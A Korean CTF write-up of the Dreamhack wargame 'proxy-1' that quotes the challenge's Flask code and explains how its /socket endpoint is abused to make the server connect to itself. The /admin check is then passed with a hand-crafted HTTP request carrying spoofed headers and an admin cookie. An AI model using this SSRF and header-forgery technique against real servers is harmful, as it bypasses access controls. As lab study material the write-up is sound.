---
title: "Dreamhack proxy-1"
category: "ctf-wargame"
date: "2026-01-06"
summary: "/socket 기능으로 서버 자신에게 연결해, 관리자 조건을 모두 맞춘 HTTP 요청을 직접 써서 보냈다."
tags: ["Wargame","Dreamhack","웹 보안","HTTP"]
status: "published"
---

`/socket` 페이지에서 host, port, data를 넣으면 서버가 그 주소로 TCP 연결을 열고 data를 그대로 보낸 뒤 응답을 보여 준다.

```py
host = request.form.get('host')
port = request.form.get('port', type=int)
data = request.form.get('data')

with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
    s.settimeout(3)
    s.connect((host, port))
    s.sendall(data.encode())
```

플래그는 `/admin`에 있는데 조건이 다섯 개다.

```py
@app.route('/admin', methods=['POST'])
def admin():
    if request.remote_addr != '127.0.0.1':
        return 'Only localhost'
    if request.headers.get('User-Agent') != 'Admin Browser':
        return 'Only Admin Browser'
    if request.headers.get('DreamhackUser') != 'admin':
        return 'Only Admin'
    if request.cookies.get('admin') != 'true':
        return 'Admin Cookie'
    if request.form.get('userid') != 'admin':
        return 'Admin id'
    return FLAG
```

## 풀이

밖에서 보내면 첫 번째 localhost 조건에서 막힌다. `/socket`으로 서버가 자기 자신(127.0.0.1:8000)에 연결하게 하면 요청이 localhost에서 온 것이 된다. 나머지 헤더, 쿠키, 폼 값은 data에 HTTP 요청을 직접 써서 맞췄다.

```http
POST /admin HTTP/1.1
User-Agent: Admin Browser
DreamhackUser: admin
Cookie: admin=true
Content-Type: application/x-www-form-urlencoded
Content-Length: 12

userid=admin
```

`Content-Length`는 본문 `userid=admin`의 길이인 12다. host에 127.0.0.1, port에 8000을 넣고 제출하니 응답에 플래그가 들어 있었다.

서버가 헤더와 쿠키 값을 검증 없이 믿기 때문에, 요청을 직접 만들 수만 있으면 관리자 조건을 전부 채울 수 있었다.
